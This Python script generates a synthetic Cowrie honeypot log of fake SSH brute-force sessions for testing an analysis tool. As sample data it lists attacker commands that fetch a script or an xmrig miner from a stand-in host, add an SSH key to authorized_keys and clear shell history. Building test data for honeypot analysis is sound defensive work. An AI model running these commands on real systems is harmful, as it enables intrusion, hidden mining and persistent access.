#!/usr/bin/env python3
"""Generate a small synthetic Cowrie-format log so you can test analyze.py without real attacks."""
import json, random
from datetime import datetime, timedelta, timezone

random.seed(7)
ips = ["203.0.113.5", "198.51.100.23", "192.0.2.77", "203.0.113.99"]  # documentation ranges
users = ["root", "admin", "ubuntu", "pi", "test"]
pwds = ["123456", "admin", "password", "root", "toor", "raspberry"]
cmds = ["uname -a", "whoami", "cat /proc/cpuinfo", "free -m",
        "cd /tmp && wget http://198.51.100.200/x.sh -O x.sh && chmod +x x.sh",
        "curl -s http://198.51.100.200/xmrig -o /tmp/xmrig",
        "echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys",
        "crontab -l", "history -c"]
t = datetime(2026, 12, 1, tzinfo=timezone.utc)
out, sid = [], 0
for ip in ips:
    for _ in range(random.randint(2, 4)):
        sid += 1
        s = f"s{sid:04d}"
        t += timedelta(minutes=random.randint(1, 30))
        ts = lambda d=0: (t + timedelta(seconds=d)).strftime("%Y-%m-%dT%H:%M:%S.000000Z")
        out.append({"eventid": "cowrie.session.connect", "src_ip": ip, "session": s, "timestamp": ts()})
        for i in range(random.randint(3, 9)):
            out.append({"eventid": "cowrie.login.failed", "src_ip": ip, "session": s,
                        "username": random.choice(users), "password": random.choice(pwds), "timestamp": ts(i * 5)})
        if random.random() < 0.6:
            out.append({"eventid": "cowrie.login.success", "src_ip": ip, "session": s,
                        "username": "root", "password": "123456", "timestamp": ts(60)})
            for i, c in enumerate(random.sample(cmds, random.randint(2, 5))):
                out.append({"eventid": "cowrie.command.input", "src_ip": ip, "session": s,
                            "input": c, "timestamp": ts(70 + i * 3)})
with open("data/sample/cowrie_sample.json", "w") as f:
    for e in out:
        f.write(json.dumps(e) + "\n")
print(f"Wrote {len(out)} events")
